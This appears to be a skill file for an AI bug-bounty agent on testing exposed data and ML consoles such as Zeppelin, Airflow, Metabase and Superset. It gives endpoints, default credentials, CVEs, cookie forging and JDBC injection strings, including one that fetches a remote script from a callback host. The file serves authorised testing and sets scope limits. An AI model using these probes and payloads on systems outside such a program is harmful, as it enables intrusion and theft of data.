---
name: data_platforms
description: Data, analytics and ML consoles — Airflow, Zeppelin, Jupyter, Spark/Flink/YARN, Superset, Metabase, Redash, Druid, Kibana, MLflow, Hue — exposed or weakly authenticated UIs whose built-in features run code, plus JDBC/connection-string attacks and per-object authorization gaps
---

# Data and ML Platforms

Data teams run consoles that are remote code execution **by design**: a
notebook paragraph, a DAG, a Flink jar, a Spark job, a SQL Lab connection.
Exposed on a company subdomain with no auth or default credentials, one page
load is a critical (Mail.ru paid $35,000 for an open Zeppelin). Behind auth,
the bugs are connection strings that reach files or code, and object-level
permissions inside the product (one team's DAG code, another team's
dashboards). Port-level exposure (9200, 8088, 8888 on raw IPs) is in
`exposed_services`; this skill is the web console on a hostname and what
its features allow.

## Find them

- Hostnames from recon: `airflow.`, `zeppelin.`, `notebook.`, `jupyter.`, `spark.`, `flink.`, `superset.`, `metabase.`, `redash.`, `druid.`, `kibana.`, `mlflow.`, `hue.`, `dagster.`, `prefect.`, `grafana.` (`technologies/grafana_prometheus`).
- `nuclei -l live.txt -tags airflow,zeppelin,jupyter,flink,spark,superset,metabase,redash,druid,kibana,mlflow,panel,default-login -rl 10`
- Titles/favicons in `/workspace/recon/<domain>/live` (`httpx -title -favicon`), screenshots (`vhost_and_visual_recon`).

## Per product — probe and signal

| Product | Unauthenticated / default check | What it gives | Stop at |
|---|---|---|---|
| Apache Zeppelin | `/api/notebook`, `/#/` loads notebooks without login; `/api/security/ticket` | notebook list; `%sh`/`%python` paragraphs = code execution | notebook **names** and the interpreter list; do not create or run a paragraph unless the program allows RCE proof |
| Jupyter / JupyterHub | `/api/kernels`, `/tree?`, `/api/contents` with no token; JupyterHub `/hub/api` | kernels = code execution, file browser | the file tree screenshot |
| Apache Airflow | `/api/v1/dags`, `/home` without login (`AUTH_ROLE_PUBLIC=Admin`), default `admin:admin` / `airflow:airflow` only on fresh installs; `/api/v1/connections` | DAG list, connection passwords, trigger = code in workers | counts and names; connections' **existence**, never their passwords |
| Apache Flink | `/jars`, `/overview`, `/jobmanager/config` without auth; `GET /jars/<id>/plan?entry-class=` (Aiven #1418891) | jar upload / plan = class loading on the cluster | the `/overview` JSON |
| Spark / YARN | Spark UI `:4040`, history `:18080`, master `:8080`; YARN `/ws/v1/cluster/apps/new-application` | job/env pages leak secrets; YARN app submission = RCE | info endpoints only |
| Apache Druid | `/druid/coordinator/v1/datasources`, `/unified-console.html` | datasource list; old versions JS-filter RCE (CVE-2021-25646) | datasource names |
| Superset | `/login/` default `admin:admin`; `/api/v1/database/` with a guest token; known default `SECRET_KEY` (`CVE-2023-27524`) → forged session cookie (`badsecrets` / `flask-unsign`) | SQL Lab on every connected database | proving the forged cookie is accepted (`/api/v1/me`), nothing more |
| Metabase | `/api/session/properties` leaks `setup-token`; `/setup` reachable; pre-auth RCE CVE-2023-38646 via `/api/setup/validate` H2 JDBC | full DB access / RCE | the leaked `setup-token` and version; run the JDBC chain only with RCE permission, `nslookup` marker |
| Redash | `/api/queries`, public dashboards, default `SECRET_KEY`/cookie secret on old installs | saved queries and results | query names |
| Kibana / OpenSearch Dashboards | `/app/home` without login, `/api/status` version for 1-days (Timelion/prototype pollution CVE-2019-7609) | index data, Console → Elasticsearch | index pattern names |
| MLflow | `/api/2.0/mlflow/experiments/search`, artifact paths (`?path=../../`) (CVE-2023-1177, 2023-6831) | experiments, artifact file read | one harmless file |
| Hue | `/hue/accounts/login` first-login creates admin on fresh installs | SQL editors | page only |

## Behind authentication — what to test with a low-privilege account

| Test | Vulnerable signal |
|---|---|
| Connection / datasource forms (Superset, Metabase, Redash, Airflow connections, Hue): JDBC URL with H2 `INIT=RUNSCRIPT FROM 'http://<id>.oast.fun/x.sql'`, PostgreSQL `socketFactory`/`sslfactory`, MySQL `allowLoadLocalInfile=true` + a rogue server, `jdbc:sqlite:/etc/hostname` | callback, file read or code execution from the server (Airflow Spark provider CVE-2023-28710) |
| Hostname fields in connections → internal IPs / metadata | SSRF (`ssrf`) |
| Another team's DAG code, dashboards, saved queries, notebooks by id (`/api/v1/dags/<id>/...`, `/api/dashboard/<id>`, `/api/notebook/<id>`) | object-level authz missing (Airflow CVE-2023-42663/42780; `idor`) |
| Viewer role calling trigger/run/edit endpoints | function-level authz (`broken_function_level_authorization`) |
| Parameters that reach templates or shell in operators (`run_id`, `conf`, Jinja in DAG params) | template/command injection (Airflow example DAG CVE-2022-40127; `ssti`) |
| Password reset / role change leaves old sessions alive | session fixation (Airflow CVE-2023-40273) |
| Version from the footer, `/api/version`, `/api/session/properties`, `/health` | `cve_queue` / `exploitation/version_1day` |

## Proof standard

- The URL and the response that proves exposure (notebook names, DAG list,
  `/overview` JSON, `setup-token`), with the version.
- What the console allows, stated from the product's documented features
  ("Zeppelin `%sh` paragraphs execute on the server") — not executed. Run a
  single `id`/`nslookup` marker only when the program explicitly permits RCE
  proof, then delete what you created.
- Never open connection passwords, query results with customer data, or
  notebook outputs beyond a redacted sample; counts and names prove access.

## Anti-patterns

- Running notebooks, DAGs, Flink jars or SQL against production data "to show impact".
- Reporting a login page or a version banner as exposure.
- Brute-forcing console logins; only documented defaults, once.
- Treating dashboards that the organisation published publicly on purpose as leaks.

## Real-world patterns

`search_disclosed_reports(query="airflow")`, `query="zeppelin"`, `query="flink"`, `query="kibana"`, `query="solr"`:

- Mail.ru #992564 — unauthenticated Zeppelin instance ($35,000).
- Aiven #1418891 — Apache Flink RCE via `GET /jars/{id}/plan` ($6,000).
- Elastic #861744 — RCE in Kibana 7.7.0 ($5,000).
- IBB #1776476 — Airflow example DAG command injection (CVE-2022-40127); #1966083 — Spark provider JDBC file read (CVE-2023-28710); #2208656 — DAG permission bypass.
- Razer #702784 — accessible Druid console on a staging payment host.
- Pornhub #188482 — unsecured Kibana/Elasticsearch.
